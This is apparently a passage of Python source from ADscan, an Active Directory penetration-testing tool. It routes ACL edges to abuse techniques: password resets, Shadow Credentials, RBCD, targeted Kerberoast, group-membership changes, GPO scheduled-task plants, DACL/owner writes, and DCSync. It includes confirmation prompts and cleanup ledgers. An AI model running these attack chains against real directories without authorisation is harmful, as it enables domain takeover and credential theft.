        # risk (it once auto-skipped in CTF and cancelled a reset the choke point
        # was about to auto-approve), so the decision is deferred to the SSOT.
        # The reset is disclosed by the choke point itself
        # (``run_exploit_force_change_password`` records ``password_changed`` /
        # ``manual_required`` only after the DC confirmed it), so a failed reset
        # leaves the ledger clean and a successful one is recorded exactly once,
        # whichever entry point reached it.
        fcp_success = shell.exploit_force_change_password(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.target_domain,
            prompt_for_user_privs_after=False,
            target_kind=effective_target_kind,
        )
        if not fcp_success:
            print_warning(
                "ForceChangePassword did not complete; the target password was not "
                "changed. No cleanup obligation was recorded."
            )
            return _ace_step_failed(
                shell,
                "ForceChangePassword did not complete; the target password was not "
                "changed",
            )

        return True

    if relation == "addkeycredentiallink":
        # AddKeyCredentialLink authorizes exactly the msDS-KeyCredentialLink write
        # → Shadow Credentials is the ONLY valid primitive (RBCD / password-reset
        # would fail ACCESS_DENIED — this edge grants neither). Force shadow-creds
        # through the existing computer/user control path (which handles the LDAP
        # write, PKINIT hash recovery, cleanup + env-ledger registration).
        if target_kind == "computer":
            if context.target_enabled is False:
                print_warning(
                    f"Target {marked_to} is disabled — Shadow Credentials needs an "
                    "enabled computer to authenticate via PKINIT."
                )
                return _ace_step_failed(
                    shell,
                    "target computer is disabled — Shadow Credentials needs an "
                    "enabled computer to authenticate via PKINIT",
                )
            return shell.exploit_control_computer_object(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_sam_or_label,
                context.target_domain,
                prompt_for_user_privs_after=False,
                forced_method="shadow",
            )
        if target_kind == "user":
            if context.target_enabled is False:
                print_warning(
                    f"Target {marked_to} is disabled — enable it before Shadow Credentials."
                )
                return _ace_step_failed(
                    shell,
                    "target user is disabled — enable it before Shadow Credentials",
                )
            # User shadow-creds: add a KeyCredentialLink to the user, PKINIT as
            # them. ForceChangePassword is NOT offered (this edge does not grant it).
            return shell.exploit_generic_all_user(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_sam_or_label,
                context.target_domain,
                prompt_for_password_fallback=False,
                prompt_for_user_privs_after=False,
                prompt_for_method_choice=True,
                allow_force_change_password=False,
                # The edge grants only msDS-KeyCredentialLink, never the SPN.
                allow_write_spn=False,
            )
        print_warning(
            f"AddKeyCredentialLink exploitation requires a user or computer target "
            f"(got '{target_kind}')."
        )
        return _ace_step_failed(
            shell,
            f"AddKeyCredentialLink requires a user or computer target (got '{target_kind}')",
        )

    if relation in {"genericall", "genericwrite", "writeaccountrestrictions"}:
        if target_kind == "gpo" and relation in {"genericall", "genericwrite"}:
            # GenericAll/GenericWrite over a groupPolicyContainer routes to the
            # native Immediate Scheduled Task plant. The GPO is fixed by the
            # path, so this is a non-interactive, single-target counterpart of
            # the operator wizard: resolve that one GPO into a
            # WritableGPOCandidate and plant + auto-rollback via the shipped
            # exploitation service (recording the change + undo in the session
            # ledger like every other executed step). (container is a distinct,
            # unimplemented technique and is intentionally left unsupported.)
            from adscan_internal.services.acl_technique_model import (  # noqa: PLC0415
                GROUP_POLICY_ABUSE,
            )

            if _technique_refused(shell, GROUP_POLICY_ABUSE, context):
                return None
            return _dispatch_gpo_immediate_task(shell, context)
        if target_kind in {"user", "computer"}:
            if _protected_target_refused(shell, context):
                return None
            if context.target_tombstoned and target_kind == "user":
                print_warning(f"Target {marked_to} is a deleted (tombstoned) object.")
                if _prompt_events.ask_as("ace_step_execution.execute_ace_step.restore_ad_recycle_bin", confirm_directory_change)(
                    shell, "Restore it from the AD Recycle Bin first?",
                    change_class=CHANGE_CLASS_OBJECT_RESTORED,
                ):
                    # Pass the tombstone DN when known; otherwise the SID +
                    # sAMAccountName so the service resolves the real Deleted-Objects
                    # DN. NEVER fall back to the bare label as a search base — that is
                    # an invalid base the DC always rejects with noSuchObject.
                    if not shell.restore_deleted_object(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_deleted_dn,
                        object_sid=context.target_sid,
                        sam_account_name=context.target_sam_or_label,
                        last_known_rdn=context.target_last_known_rdn,
                    ):
                        print_warning(
                            f"Could not restore {marked_to}. Skipping exploitation."
                        )
                        return _ace_step_failed(
                            shell,
                            "could not restore the tombstoned target from the AD "
                            "Recycle Bin",
                        )
                    # Reanimated. target_enabled was read from the tombstone's
                    # PRESERVED userAccountControl, so the enable-first check below
                    # still fires for a restored-but-disabled account.
                else:
                    print_warning(
                        f"Skipping exploitation for tombstoned target {marked_to}."
                    )
                    return False
            if context.target_enabled is False and target_kind == "user":
                print_warning(f"Target {marked_to} is disabled.")
                if _prompt_events.ask_as("ace_step_execution.execute_ace_step.try_enable_first", confirm_directory_change)(
                    shell, "Do you want to try to enable it first?",
                    change_class=CHANGE_CLASS_ACCOUNT_ENABLED,
                ):
                    if not shell.enable_user(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_sam_or_label,
                    ):
                        print_warning(
                            f"Could not enable {marked_to}. Skipping exploitation."
                        )
                        return _ace_step_failed(
                            shell,
                            "could not enable the disabled target user before "
                            "exploitation",
                        )
                else:
                    print_warning(
                        f"Skipping exploitation for disabled target {marked_to}."
                    )
                    return False
            if context.target_enabled is False and target_kind == "computer":
                print_warning(f"Target {marked_to} is disabled.")
                if _prompt_events.ask_as("ace_step_execution.execute_ace_step.try_enable_first_2", confirm_directory_change)(
                    shell, "Do you want to try to enable it first?",
                    change_class=CHANGE_CLASS_ACCOUNT_ENABLED,
                ):
                    if not shell.enable_computer(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_sam_or_label,
                    ):
                        print_warning(
                            f"Could not enable {marked_to}. Skipping exploitation."
                        )
                        return _ace_step_failed(
                            shell,
                            "could not enable the disabled target computer before "
                            "exploitation",
                        )
                else:
                    print_warning(
                        f"Skipping exploitation for disabled target {marked_to}."
                    )
                    return False
            if target_kind == "computer":
                computer_helper = getattr(
                    shell, "exploit_control_computer_object", None
                )
                if callable(computer_helper):
                    if relation == "writeaccountrestrictions":
                        # WriteAccountRestrictions grants ONLY the
                        # User-Account-Restrictions property-set write, which covers
                        # msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD) but NOT
                        # msDS-KeyCredentialLink (Shadow Credentials). On an
                        # ADCS-present domain the helper auto-selects shadow-creds
                        # first and would hit ACCESS_DENIED, so pin the technique to
                        # RBCD (RBCD needs no PKINIT/enabled-computer guard the way
                        # shadow does).
                        return computer_helper(
                            context.domain,
                            context.exec_username,
                            context.exec_password,
                            context.target_sam_or_label,
                            context.target_domain,
                            prompt_for_user_privs_after=False,
                            forced_method="rbcd",
                        )
                    # GenericAll/GenericWrite grant BOTH primitives → keep the
                    # shadow-vs-RBCD method choice.
                    return computer_helper(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_sam_or_label,
                        context.target_domain,
                        prompt_for_user_privs_after=False,
                        prompt_for_method_choice=True,
                    )
                if relation in {"genericall", "genericwrite"}:
                    # Backwards compatibility for older shell stubs while the
                    # dedicated computer-object helper rolls out.
                    return shell.exploit_generic_all_user(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_sam_or_label,
                        context.target_domain,
                        # The user-takeover ladder: shadow credentials, a targeted
                        # Kerberoast, then the reset last, each as the relation grants
                        # it and the policy allows it (decided inside the helper).
                        prompt_for_password_fallback=True,
                        prompt_for_user_privs_after=False,
                        prompt_for_method_choice=True,
                        allow_force_change_password=relation_grants_password_reset(relation),
                        allow_shadow_credentials=relation_grants_key_credential_write(
                            relation
                        ),
                        allow_write_spn=relation_grants_spn_write(relation),
                    )
                print_warning(
                    "Computer-object control exploitation helper is unavailable in this shell context."
                )
                return _ace_step_failed(
                    shell,
                    "computer-object control exploitation helper is unavailable in "
                    "this shell context",
                )

            # The helper records each write it actually makes, at its own seam:
            # the shadow credential (only when written), the targeted-Kerberoast
            # SPN, or the password reset. Recording a fixed kind here once
            # labelled an SPN or a reset as shadow credentials.
            return shell.exploit_generic_all_user(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_sam_or_label,
                context.target_domain,
                # The user-takeover ladder: shadow credentials, a targeted
                # Kerberoast, then the reset last, each as the relation grants
                # it and the policy allows it (decided inside the helper).
                prompt_for_password_fallback=True,
                prompt_for_user_privs_after=False,
                prompt_for_method_choice=True,
                allow_force_change_password=relation_grants_password_reset(relation),
                allow_shadow_credentials=relation_grants_key_credential_write(
                    relation
                ),
                allow_write_spn=relation_grants_spn_write(relation),
            )

        if target_kind == "ou":
            if relation != "genericall":
                # GenericWrite (and WriteAccountRestrictions) carry no WRITE_DAC:
                # they cannot add the inheritable ACE.
                return _ace_step_failed(
                    shell,
                    "GenericWrite on an organizational unit does not grant DACL "
                    "modification; linking a Group Policy object to it (gPLink) is "
                    "not automated",
                )
            return _exploit_ou_inheritance(shell, context)

        if target_kind == "domain":
            if relation != "genericall":
                # GenericWrite cannot modify the DACL - gated upstream in
                # describe_ace_relation_support, but kept defensive here.
                print_warning(
                    "GenericWrite on a Domain object does not grant DACL "
                    "modification; DCSync is not reachable through this edge."
                )
                return _ace_step_failed(
                    shell,
                    "GenericWrite on a Domain object does not grant DACL modification; "
                    "DCSync is not reachable through this edge",
                )
            # The replication grant exists only to serve DCSync: refused before
            # the DACL is touched when the policy excludes either.
            if _replication_grant_refused(shell, context):
                return None
            return _execute_genericall_domain_dcsync(shell, context)

        if target_kind == "group":
            # AddMember is its own check: the GenericAll / Owns switch never adds
            # a member when the policy excludes AddMember, nor on a protected
            # group whose change no available account could undo.
            if _add_member_refused(shell, context):
                return None
            # RBCD coordination: a downstream AllowedToAct on this group needs an
            # owned SPN-bearing member (S4U requires an SPN). When the look-ahead
            # resolved one, default to it instead of the path-source executor — a
            # member without an SPN would fail the RBCD with KDC_ERR_BADOPTION.
            add_default = context.member_to_add or context.exec_username
            if context.member_to_add:
                print_info(
                    f"[dim]Add member:[/dim] the next step is resource-based "
                    f"constrained delegation (AllowedToAct) on {marked_to}, which "
                    f"needs an SPN-bearing member. ADscan selected the owned account "
                    f"{mark_sensitive(context.member_to_add, 'user')} — adding it so "
                    "the delegation ticket can be minted."
                )
            else:
                print_info(
                    f"[dim]Add member:[/dim] select a user to add to group {marked_to}."
                    " This modifies group membership in Active Directory."
                )
            changed_username = _prompt_events.ask_as("ace_step_execution.execute_ace_step.enter_user_add", Prompt.ask)(
                "Enter the user to add",
                default=add_default,
            )
            changed_username = _sanitize_prompt_account(changed_username)
            result = shell.exploit_add_member(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_sam_or_label,
                changed_username,
                context.target_domain,
                enumerate_aces_after=False,
            )
            membership_outcome = _consume_group_membership_operation_outcome(shell)
            if result is True:
                _set_last_ace_execution_outcome(
                    shell,
                    {
                        "key": "group_membership_changed",
                        "domain": context.domain,
                        "target_domain": context.target_domain,
                        "target_group": context.target_sam_or_label,
                        "added_user": changed_username,
                        "exec_username": context.exec_username,
                        "exec_password": context.exec_password,
                        "cleanup_required": not bool(
                            membership_outcome.get("already_member")
                        ),
                        "membership_already_present": bool(
                            membership_outcome.get("already_member")
                        ),
                        "ledger_change_id": membership_outcome.get(
                            "ledger_change_id"
                        ),
                    },
                )
            return result

        print_warning(
            f"GenericAll/GenericWrite exploitation not supported for target type {context.target_kind}."
        )
        return _ace_step_failed(
            shell,
            f"GenericAll/GenericWrite exploitation not supported for target type "
            f"'{context.target_kind}'",
        )

    if relation == "addself":
        if _add_member_refused(shell, context):
            return None
        print_info(
            f"[dim]Add self:[/dim] adding {mark_sensitive(context.exec_username, 'user')}"
            f" to group {marked_to}."
            " This modifies group membership in Active Directory."
        )
        result = shell.exploit_add_member(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.exec_username,
            context.target_domain,
            enumerate_aces_after=False,
        )
        membership_outcome = _consume_group_membership_operation_outcome(shell)
        if result is True:
            _set_last_ace_execution_outcome(
                shell,
                {
                    "key": "group_membership_changed",
                    "domain": context.domain,
                    "target_domain": context.target_domain,
                    "target_group": context.target_sam_or_label,
                    "added_user": context.exec_username,
                    "exec_username": context.exec_username,
                    "exec_password": context.exec_password,
                    "cleanup_required": not bool(
                        membership_outcome.get("already_member")
                    ),
                    "membership_already_present": bool(
                        membership_outcome.get("already_member")
                    ),
                    "ledger_change_id": membership_outcome.get("ledger_change_id"),
                },
            )
        return result

    if relation == "addmember":
        if _add_member_refused(shell, context):
            return None
        # RBCD coordination (see the genericall/genericwrite group branch): a
        # downstream AllowedToAct on this group needs an SPN-bearing member.
        add_default = context.member_to_add or context.exec_username
        if context.member_to_add:
            print_info(
                f"[dim]Add member:[/dim] the next step is resource-based "
                f"constrained delegation (AllowedToAct) on {marked_to}, which needs "
                f"an SPN-bearing member. ADscan selected the owned account "
                f"{mark_sensitive(context.member_to_add, 'user')} — adding it so the "
                "delegation ticket can be minted."
            )
        else:
            print_info(
                f"[dim]Add member:[/dim] select a user to add to group {marked_to}."
                " This modifies group membership in Active Directory."
            )
        changed_username = _prompt_events.ask_as("ace_step_execution.execute_ace_step.enter_user_add_2", Prompt.ask)(
            "Enter the user to add",
            default=add_default,
        )
        changed_username = _sanitize_prompt_account(changed_username)
        result = shell.exploit_add_member(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            changed_username,
            context.target_domain,
            enumerate_aces_after=False,
        )
        membership_outcome = _consume_group_membership_operation_outcome(shell)
        if result is True:
            _set_last_ace_execution_outcome(
                shell,
                {
                    "key": "group_membership_changed",
                    "domain": context.domain,
                    "target_domain": context.target_domain,
                    "target_group": context.target_sam_or_label,
                    "added_user": changed_username,
                    "exec_username": context.exec_username,
                    "exec_password": context.exec_password,
                    "cleanup_required": not bool(
                        membership_outcome.get("already_member")
                    ),
                    "membership_already_present": bool(
                        membership_outcome.get("already_member")
                    ),
                    "ledger_change_id": membership_outcome.get("ledger_change_id"),
                },
            )
        return result

    if relation == "owns":
        # The technique Phase 2 performs on a group / domain is its own check;
        # ask before Phase 1 writes the FullControl ACE, so a chain the policy
        # refuses leaves the directory untouched.
        if target_kind == "group" and _add_member_refused(shell, context):
            return None
        if target_kind == "domain" and _replication_grant_refused(shell, context):
            return None
        if target_kind == "ou":
            from adscan_internal.services.acl_technique_model import (  # noqa: PLC0415
                OU_INHERITANCE_ABUSE,
            )

            if _technique_refused(shell, OU_INHERITANCE_ABUSE, context):
                return None
        if target_kind in {"user", "computer"} and _protected_target_refused(
            shell, context
        ):
            return None
        # Phase 1: leverage ownership to write FullControl DACL entry (no owneredit needed).
        owns_ok = shell.exploit_owns(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.target_domain,
            target_kind,
        )
        if not owns_ok:
            return False

        # Phase 2: FullControl is now granted; chain to the same target-specific
        # actions as GenericAll.  Print a separator so the operator sees the two
        # phases clearly in the terminal output.
        print_info(
            "[green]Phase 2/2[/green] FullControl granted. "
            "Chaining to target-specific exploitation…"
        )

        if target_kind in {"user", "computer"}:
            if context.target_enabled is False and target_kind == "user":
                print_warning(f"Target {marked_to} is disabled.")
                if _prompt_events.ask_as("ace_step_execution.execute_ace_step.try_enable_first_3", confirm_directory_change)(
                    shell, "Do you want to try to enable it first?",
                    change_class=CHANGE_CLASS_ACCOUNT_ENABLED,
                ):
                    if not shell.enable_user(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_sam_or_label,
                    ):
                        print_warning(f"Could not enable {marked_to}. Skipping.")
                        return False
                else:
                    return False
            if target_kind == "computer":
                computer_helper = getattr(
                    shell, "exploit_control_computer_object", None
                )
                if callable(computer_helper):
                    return computer_helper(
                        context.domain,
                        context.exec_username,
                        context.exec_password,
                        context.target_sam_or_label,
                        context.target_domain,
                        prompt_for_user_privs_after=False,
                        prompt_for_method_choice=True,
                    )
                return shell.exploit_generic_all_user(
                    context.domain,
                    context.exec_username,
                    context.exec_password,
                    context.target_sam_or_label,
                    context.target_domain,
                    # The user-takeover ladder: shadow credentials, a targeted
                    # Kerberoast, then the reset last, each as the relation grants
                    # it and the policy allows it (decided inside the helper).
                    prompt_for_password_fallback=True,
                    prompt_for_user_privs_after=False,
                    prompt_for_method_choice=True,
                    allow_force_change_password=relation_grants_password_reset(relation),
                    allow_shadow_credentials=relation_grants_key_credential_write(
                        relation
                    ),
                    allow_write_spn=relation_grants_spn_write(relation),
                )
            # Ownership grants FullControl, so the reset right is there; the
            # policy and the account are decided inside the helper.
            return shell.exploit_generic_all_user(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_sam_or_label,
                context.target_domain,
                # The user-takeover ladder: shadow credentials, a targeted
                # Kerberoast, then the reset last, each as the relation grants
                # it and the policy allows it (decided inside the helper).
                prompt_for_password_fallback=True,
                prompt_for_user_privs_after=False,
                prompt_for_method_choice=True,
                allow_force_change_password=relation_grants_password_reset(relation),
                allow_shadow_credentials=relation_grants_key_credential_write(
                    relation
                ),
                allow_write_spn=relation_grants_spn_write(relation),
            )

        if target_kind == "ou":
            # Phase 1 already gave full control; the technique gate ran before it.
            return _grant_ou_inheritance(shell, context)

        if target_kind == "group":
            # AddMember is its own check: the GenericAll / Owns switch never adds
            # a member when the policy excludes AddMember, nor on a protected
            # group whose change no available account could undo.
            if _add_member_refused(shell, context):
                return None
            # RBCD coordination: a downstream AllowedToAct on this group needs an
            # owned SPN-bearing member (S4U requires an SPN). When the look-ahead
            # resolved one, default to it instead of the path-source executor — a
            # member without an SPN would fail the RBCD with KDC_ERR_BADOPTION.
            add_default = context.member_to_add or context.exec_username
            if context.member_to_add:
                print_info(
                    f"[dim]Add member:[/dim] the next step is resource-based "
                    f"constrained delegation (AllowedToAct) on {marked_to}, which "
                    f"needs an SPN-bearing member. ADscan selected the owned account "
                    f"{mark_sensitive(context.member_to_add, 'user')} — adding it so "
                    "the delegation ticket can be minted."
                )
            else:
                print_info(
                    f"[dim]Add member:[/dim] select a user to add to group {marked_to}."
                    " This modifies group membership in Active Directory."
                )
            changed_username = _prompt_events.ask_as("ace_step_execution.execute_ace_step.enter_user_add_3", Prompt.ask)(
                "Enter the user to add",
                default=add_default,
            )
            changed_username = _sanitize_prompt_account(changed_username)
            result = shell.exploit_add_member(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_sam_or_label,
                changed_username,
                context.target_domain,
                enumerate_aces_after=False,
            )
            membership_outcome = _consume_group_membership_operation_outcome(shell)
            if result is True:
                _set_last_ace_execution_outcome(
                    shell,
                    {
                        "key": "group_membership_changed",
                        "domain": context.domain,
                        "target_domain": context.target_domain,
                        "target_group": context.target_sam_or_label,
                        "added_user": changed_username,
                        "exec_username": context.exec_username,
                        "exec_password": context.exec_password,
                        "cleanup_required": not bool(
                            membership_outcome.get("already_member")
                        ),
                        "membership_already_present": bool(
                            membership_outcome.get("already_member")
                        ),
                        "ledger_change_id": membership_outcome.get(
                            "ledger_change_id"
                        ),
                    },
                )
            return result

        if target_kind == "domain":
            # After granting DCSync rights via dacledit, trigger DCSync.
            return shell.dcsync(
                context.domain,
                context.exec_username,
                context.exec_password,
                context.target_domain,
            )

        print_warning(
            f"Owns exploitation not supported for target type {context.target_kind}."
        )
        return False

    if relation == "writedacl":
        if (target_kind or "").strip().lower() == "gpo":
            # Grant-then-edit on a GPO is not automated: granting the ACE alone
            # proves no control of the policy, so never report success for it
            # (consistent with the support gate). The GenericAll / GenericWrite
            # edge to the same GPO is the executed path.
            return _ace_step_failed(
                shell,
                "WriteDACL on a Group Policy object needs a grant-then-edit chain that "
                "is not automated; the GenericAll or GenericWrite edge to the same GPO "
                "is executed instead.",
            )
        if target_kind == "ou":
            # WriteDACL can add the inheritable ACE itself.
            return _exploit_ou_inheritance(shell, context)
        if target_kind == "domain" and _replication_grant_refused(shell, context):
            return None
        if target_kind in {"user", "group", "computer"} and _protected_target_refused(
            shell, context
        ):
            return None
        target_type = (
            target_kind if target_kind in {"user", "group", "domain"} else target_kind
        )
        # Recorded by the seam (``run_exploit_write_dacl``) once the ACE is written.
        return shell.exploit_write_dacl(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.target_domain,
            target_type,
            followup_after=False,
        )

    if relation == "writeowner":
        if target_kind not in {"user", "group"}:
            print_warning(
                f"WriteOwner exploitation is only implemented for User/Group targets (got {context.target_kind})."
            )
            return False
        if _protected_target_refused(shell, context):
            return None
        if _owner_change_refused(shell, context):
            return None
        # Recorded by the seam (``run_exploit_write_owner``), with the prior owner
        # read from the security descriptor the write replaced.
        return shell.exploit_write_owner(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.target_domain,
            target_kind,
            followup_after=False,
        )

    if relation == "writespn":
        if target_kind not in {"user", "computer"}:
            print_warning(
                f"WriteSPN exploitation is only implemented for User/Computer targets (got {context.target_kind})."
            )
            return False
        # Recorded by the seam (``run_exploit_write_spn``) only when it added the
        # SPN; an SPN the account already held is never recorded, so never removed.
        return shell.exploit_write_spn(
            context.domain,
            context.exec_username,
            context.exec_password,
            context.target_sam_or_label,
            context.target_domain,
        )

    # Defensive: should not happen due to ACL_ACE_RELATIONS guard.
    try:
        telemetry.capture_exception(
            RuntimeError(f"Unhandled ACE relation: {context.relation}")
        )
    except Exception:
        pass
    return None
